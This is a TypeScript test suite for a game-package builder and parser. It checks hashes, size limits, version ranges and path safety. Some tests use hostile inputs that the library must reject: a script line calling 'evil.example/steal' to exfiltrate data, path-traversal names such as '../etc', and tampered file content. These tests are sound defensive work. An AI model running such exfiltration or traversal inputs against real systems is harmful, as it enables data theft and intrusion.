import { test } from "node:test";
import assert from "node:assert/strict";
import {
  buildPackage, parsePackage, compareVersions, isNewerVersion,
  satisfiesEngineRange, buildPackageR2Key, PackageValidationError,
} from "../src/index.ts";
import type { GameManifest } from "../src/index.ts";

const manifest: GameManifest = {
  formatVersion: 1,
  gameId: "game-1",
  developerId: "dev-1",
  version: "1.0.0",
  engineCompatibility: ">=0.1.0 <1.0.0",
  entryScene: "scenes/main.json",
  maxPlayers: 20,
  gameMode: "adventure",
  permissions: ["spawn-object", "messages"],
  assets: ["scenes/main.json", "assets/tree.glb", "scripts/main.js"],
};

function sampleFiles(): Map<string, string> {
  return new Map([
    ["scenes/main.json", JSON.stringify({ name: "Main", objects: [] })],
    ["assets/tree.glb", "fake-glb-bytes"],
    ["scripts/main.js", 'game.showMessage("all", "Welcome");'],
  ]);
}

test("build/parse round-trip preserves files and manifest", async () => {
  const built = await buildPackage(sampleFiles(), manifest);
  assert.equal(built.files.length, 3);
  assert.match(built.sha256, /^[0-9a-f]{64}$/);

  const parsed = await parsePackage(built.bytes);
  assert.equal(parsed.ok, true, JSON.stringify(parsed.report));
  assert.deepEqual(parsed.manifest, manifest);
  assert.equal(
    new TextDecoder().decode(parsed.files.get("scripts/main.js")),
    'game.showMessage("all", "Welcome");',
  );
});

test("build is deterministic regardless of input order", async () => {
  const a = await buildPackage(sampleFiles(), manifest);
  const reversed = new Map([...sampleFiles()].reverse());
  const b = await buildPackage(reversed, manifest);
  assert.equal(a.sha256, b.sha256);
  assert.deepEqual(a.bytes, b.bytes);
});

test("tampered file content is detected by hash mismatch", async () => {
  const built = await buildPackage(sampleFiles(), manifest);
  const container = JSON.parse(new TextDecoder().decode(built.bytes));
  // Swap in different content of the same length without updating the hash.
  const entry = container.files.find((f: { path: string }) => f.path === "assets/tree.glb");
  entry.contentBase64 = btoa("evil-glb-bytes");
  const parsed = await parsePackage(JSON.stringify(container));
  assert.equal(parsed.ok, false);
  assert.ok(parsed.report.errors.some((e) => e.code === "hash-mismatch"));
});

test("protected character/engine paths are rejected at build and parse", async () => {
  const files = sampleFiles();
  files.set("character/boy.glb", "replacement character");
  await assert.rejects(buildPackage(files, manifest), PackageValidationError);

  const built = await buildPackage(sampleFiles(), manifest);
  const container = JSON.parse(new TextDecoder().decode(built.bytes));
  container.files.push({
    path: "engine/movement.js", size: 4,
    sha256: "0".repeat(64), contentBase64: btoa("hack"),
  });
  const parsed = await parsePackage(JSON.stringify(container));
  assert.equal(parsed.ok, false);
  assert.ok(parsed.report.errors.some((e) => e.code === "unsafe-path"));
});

test("unsafe paths, duplicates and disallowed types are rejected", async () => {
  for (const bad of ["../escape.json", "/abs.json", "a\\b.json", "scenes//main.json", "evil.exe"]) {
    const files = sampleFiles();
    files.set(bad, "x");
    await assert.rejects(buildPackage(files, manifest), PackageValidationError, bad);
  }
  const built = await buildPackage(sampleFiles(), manifest);
  const container = JSON.parse(new TextDecoder().decode(built.bytes));
  container.files.push(container.files[0]); // duplicate entry
  const parsed = await parsePackage(JSON.stringify(container));
  assert.equal(parsed.ok, false);
  assert.ok(parsed.report.errors.some((e) => e.code === "duplicate-path"));
});

test("oversize packages and files are rejected", async () => {
  await assert.rejects(
    buildPackage(sampleFiles(), manifest, { limits: { maxTotalBytes: 10 } }),
    /total .* bytes/,
  );
  await assert.rejects(
    buildPackage(sampleFiles(), manifest, { limits: { maxSingleFileBytes: 5 } }),
    /single-file limit/,
  );
  await assert.rejects(
    buildPackage(sampleFiles(), manifest, { limits: { maxFiles: 2 } }),
    /limit is 2/,
  );
  // Parse enforces the same limits on an already-built package.
  const built = await buildPackage(sampleFiles(), manifest);
  const parsed = await parsePackage(built.bytes, { limits: { maxTotalBytes: 10 } });
  assert.equal(parsed.ok, false);
  assert.ok(parsed.report.errors.some((e) => e.code === "package-too-large"));
});

test("scripts failing SDK validation reject the package", async () => {
  const files = sampleFiles();
  files.set("scripts/main.js", 'fetch("https://evil.example/steal");');
  await assert.rejects(buildPackage(files, manifest), /fetch/);
});

test("missing entry scene / manifest asset / bad permission are rejected", async () => {
  const noScene = sampleFiles();
  noScene.delete("scenes/main.json");
  await assert.rejects(buildPackage(noScene, manifest), /Entry scene/);

  await assert.rejects(
    buildPackage(sampleFiles(), { ...manifest, assets: ["assets/missing.png"] }),
    /not in the package/,
  );
  await assert.rejects(
    buildPackage(sampleFiles(), { ...manifest, permissions: ["character.speed"] }),
    /permission/,
  );
  await assert.rejects(
    buildPackage(sampleFiles(), { ...manifest, maxPlayers: 51 }),
    /maxPlayers/,
  );
});

test("engine compatibility ranges", async () => {
  assert.equal(satisfiesEngineRange(">=0.1.0", "0.1.0"), true);
  assert.equal(satisfiesEngineRange(">=0.1.0 <1.0.0", "0.9.9"), true);
  assert.equal(satisfiesEngineRange(">=0.1.0 <1.0.0", "1.0.0"), false);
  assert.equal(satisfiesEngineRange("^1.2.3", "1.9.0"), true);
  assert.equal(satisfiesEngineRange("^1.2.3", "2.0.0"), false);
  assert.equal(satisfiesEngineRange("^0.2.3", "0.3.0"), false);
  assert.equal(satisfiesEngineRange("~1.2.3", "1.2.9"), true);
  assert.equal(satisfiesEngineRange("~1.2.3", "1.3.0"), false);
  assert.equal(satisfiesEngineRange("garbage", "1.0.0"), false);
  await assert.rejects(
    buildPackage(sampleFiles(), { ...manifest, engineCompatibility: ">=9.0.0" }),
    /engine/,
  );
});

test("version comparison and update checks", () => {
  assert.equal(compareVersions("1.0.0", "1.0.0"), 0);
  assert.equal(compareVersions("1.0.1", "1.0.0"), 1);
  assert.equal(compareVersions("1.9.0", "1.10.0"), -1);
  assert.equal(compareVersions("2.0.0-beta", "2.0.0"), -1);
  assert.equal(isNewerVersion("1.0.1", "1.0.0"), true);
  assert.equal(isNewerVersion("1.0.0", "1.0.0"), false);
  assert.equal(isNewerVersion("0.9.0", "1.0.0"), false);
  assert.equal(isNewerVersion("1.0.0", null), true);
  assert.equal(isNewerVersion("not-a-version", "1.0.0"), false);
  assert.throws(() => compareVersions("1.0", "1.0.0"));
});

test("immutable R2 keys validate ids and versions", () => {
  assert.equal(
    buildPackageR2Key("game-1", "1.2.3"),
    "games/game-1/versions/1.2.3/package.gvpkg",
  );
  assert.throws(() => buildPackageR2Key("../etc", "1.0.0"));
  assert.throws(() => buildPackageR2Key("game-1", "../../1.0.0"));
  assert.throws(() => buildPackageR2Key("game/1", "1.0.0"));
});

test("garbage input parses to a report, not an exception", async () => {
  const parsed = await parsePackage("this is not a package");
  assert.equal(parsed.ok, false);
  assert.equal(parsed.manifest, null);
  assert.ok(parsed.report.errors.length > 0);
});
